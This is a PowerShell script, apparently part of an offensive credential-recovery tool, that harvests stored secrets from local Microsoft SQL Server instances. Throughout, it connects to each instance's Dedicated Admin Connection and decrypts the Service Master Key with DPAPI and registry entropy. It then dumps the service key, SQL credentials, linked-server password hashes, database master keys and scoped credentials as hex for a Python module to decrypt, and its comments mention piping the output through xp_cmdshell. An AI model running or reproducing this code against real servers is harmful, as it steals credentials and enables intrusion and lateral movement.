# Collects the raw material needed to recover MSSQL stored secrets. The crypto is
# split in two: the Service Master Key (SMK) is a DPAPI blob that can only be
# decrypted on the host (DPAPI master key is local), so that step stays here; the
# symmetric decryption of each secret with the SMK is done by the Python module.
#
# This script therefore only:
#   1. reaches each instance's Dedicated Admin Connection (DAC, loopback only),
#   2. DPAPI-unprotects the SMK to get the Service Key,
#   3. prints the Service Key and every encrypted secret as hex.
#
# Output lines (fields are space-separated, every field hex-encoded so names with
# spaces survive the xp_cmdshell pipe; '-' means an empty field):
#   INST <instance> <servicekey>
#   CRED <instance> <name> <identity> <imageval>
#   LINK <instance> <srvname> <login> <pwdhash>
#   DMK  <instance> <database> <dmk_eskm>            (DMK encrypted by the SMK)
#   DSC  <instance> <database> <name> <identity> <imageval>  (database-scoped credential)
#   SKIP <instance> <reason>

Add-Type -AssemblyName System.Security

function Hex([byte[]]$b) { if ($b -and $b.Length) { -join ($b | ForEach-Object { $_.ToString('x2') }) } else { '-' } }
function HexStr([string]$s) { if ([string]::IsNullOrEmpty($s)) { '-' } else { Hex ([System.Text.Encoding]::UTF8.GetBytes($s)) } }

$ComputerName = $env:COMPUTERNAME
$SqlInstances = (Get-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server' -Name InstalledInstances).InstalledInstances

foreach ($InstanceName in $SqlInstances) {
    $iHex = HexStr $InstanceName

    # Connect to THIS specific instance over shared memory (lpc:), so the SMK, the
    # DAC port and the registry entropy all belong to the same instance (a generic
    # 127.0.0.1 connection would mix instances on a multi-instance host).
    if ($InstanceName -eq "MSSQLSERVER") { $DiscoverString = "Server=lpc:$ComputerName;Trusted_Connection=True" }
    else { $DiscoverString = "Server=lpc:$ComputerName\$InstanceName;Trusted_Connection=True" }

    # The DAC rarely listens on the default port 1434 (it uses a dynamic port, and
    # the "ADMIN:" prefix only finds it through SQL Browser). We read the DAC port
    # from the loopback TSQL listener, then connect straight to it: that is a local
    # DAC session, so no "remote admin connections" needs to be enabled.
    try {
        $Discover = New-Object System.Data.SqlClient.SqlConnection($DiscoverString)
        $Discover.Open()
        $DacPort = (New-Object System.Data.SqlClient.SqlCommand("SELECT TOP 1 port FROM sys.dm_tcp_listener_states WHERE is_ipv4 = 1 AND ip_address = '127.0.0.1'", $Discover)).ExecuteScalar()
        $Discover.Close()
    }
    catch { Write-Output "SKIP $iHex $(HexStr ("Instance '" + $InstanceName + "' is not reachable, skipping."))"; continue }

    if (-not $DacPort) { Write-Output "SKIP $iHex $(HexStr ("No loopback DAC listener for instance '" + $InstanceName + "', skipping."))"; continue }

    try {
        $Conn = New-Object System.Data.SqlClient.SqlConnection("Server=tcp:127.0.0.1,$DacPort;Trusted_Connection=True")
        $Conn.Open()
    }
    catch { Write-Output "SKIP $iHex $(HexStr ("Couldn't open DAC on instance '" + $InstanceName + "' (port " + $DacPort + "), skipping."))"; continue }

    # Read the machine-DPAPI copy of the SMK (strip the 8-byte SQL header) and
    # unprotect it with the instance entropy to obtain the Service Key.
    $reader = (New-Object System.Data.SqlClient.SqlCommand("SELECT crypt_property FROM sys.key_encryptions WHERE key_id=102 AND thumbprint=0x0300000001", $Conn)).ExecuteReader()
    if (-not $reader.Read()) { $reader.Close(); $Conn.Close(); Write-Output "SKIP $iHex $(HexStr 'No Service Master Key found, skipping.')"; continue }
    [byte[]]$Smk = $reader["crypt_property"]
    $reader.Close()
    $Smk = $Smk[8..($Smk.Length - 1)]

    $RegPath = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL").$InstanceName
    [byte[]]$Entropy = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$RegPath\Security").Entropy

    try {
        $ServiceKey = [System.Security.Cryptography.ProtectedData]::Unprotect($Smk, $Entropy, [System.Security.Cryptography.DataProtectionScope]::LocalMachine)
    }
    catch { $Conn.Close(); Write-Output "SKIP $iHex $(HexStr ("Couldn't decrypt the Service Master Key for '" + $InstanceName + "', skipping."))"; continue }

    Write-Output "INST $iHex $(Hex $ServiceKey)"

    # sql credentials
    $cr = (New-Object System.Data.SqlClient.SqlCommand("SELECT c.name, c.credential_identity, ov.imageval FROM sys.credentials c JOIN sys.sysobjvalues ov ON c.credential_id = ov.objid WHERE ov.valclass = 28 AND ov.valnum = 2", $Conn)).ExecuteReader()
    while ($cr.Read()) {
        Write-Output "CRED $iHex $(HexStr ([string]$cr['name'])) $(HexStr ([string]$cr['credential_identity'])) $(Hex ([byte[]]$cr['imageval']))"
    }
    $cr.Close()

    # linked server logins
    $ls = (New-Object System.Data.SqlClient.SqlCommand("SELECT srv.srvname, l.name, l.pwdhash FROM master.sys.syslnklgns l JOIN master.sys.sysservers srv ON l.srvid = srv.srvid WHERE LEN(l.pwdhash) > 0", $Conn)).ExecuteReader()
    while ($ls.Read()) {
        Write-Output "LINK $iHex $(HexStr ([string]$ls['srvname'])) $(HexStr ([string]$ls['name'])) $(Hex ([byte[]]$ls['pwdhash']))"
    }
    $ls.Close()

    # database-scoped credentials: the secret lives in each database and is protected
    # by that database's master key (DMK), which is itself encrypted by the SMK (its
    # ESKM copy). We walk the databases on the SAME DAC connection (the DAC allows a
    # single connection), emitting the DMK blob and the scoped secrets for Python to
    # chain-decrypt (ServiceKey -> DMK -> secret).
    $dbReader = (New-Object System.Data.SqlClient.SqlCommand("SELECT name FROM sys.databases WHERE state_desc = 'ONLINE' AND database_id <> 2", $Conn)).ExecuteReader()
    $Databases = @()
    while ($dbReader.Read()) { $Databases += [string]$dbReader['name'] }
    $dbReader.Close()

    foreach ($Database in $Databases) {
        try { $Conn.ChangeDatabase($Database) } catch { continue }

        $sc = (New-Object System.Data.SqlClient.SqlCommand("SELECT cc.name, cc.credential_identity, ov.imageval FROM sys.database_scoped_credentials cc JOIN sys.sysobjvalues ov ON ov.objid = cc.credential_id WHERE ov.valclass = 28 AND ov.valnum = 2", $Conn)).ExecuteReader()
        $Scoped = @()
        while ($sc.Read()) { $Scoped += , @([string]$sc['name'], [string]$sc['credential_identity'], (Hex ([byte[]]$sc['imageval']))) }
        $sc.Close()
        if ($Scoped.Count -eq 0) { continue }

        $dmk = (New-Object System.Data.SqlClient.SqlCommand("SELECT TOP 1 crypt_property FROM sys.key_encryptions WHERE key_id = 101 AND crypt_type = 'ESKM'", $Conn)).ExecuteReader()
        $DmkHex = '-'
        if ($dmk.Read()) { $DmkHex = Hex ([byte[]]$dmk['crypt_property']) }
        $dmk.Close()

        $dHex = HexStr $Database
        Write-Output "DMK $iHex $dHex $DmkHex"
        foreach ($s in $Scoped) { Write-Output "DSC $iHex $dHex $(HexStr $s[0]) $(HexStr $s[1]) $($s[2])" }
    }

    $Conn.Close()
}
